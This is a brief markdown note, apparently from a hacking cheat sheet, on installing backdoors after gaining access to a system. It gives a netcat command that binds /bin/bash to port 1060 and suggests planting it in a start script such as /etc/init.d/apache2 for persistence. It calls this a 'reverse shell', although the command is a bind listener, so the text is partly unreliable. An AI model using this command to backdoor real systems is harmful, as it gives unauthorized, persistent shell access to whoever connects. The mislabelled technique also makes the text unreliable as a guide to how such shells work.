# Installing Backdoors

This can only be done once access to a system is obtained

## Simple Netcat Backddor

Netcat reverse shell: `nc -l -e /bin/bash -p 1060`

This command can be entereed into a start script (such as /etc/init.d/apache2)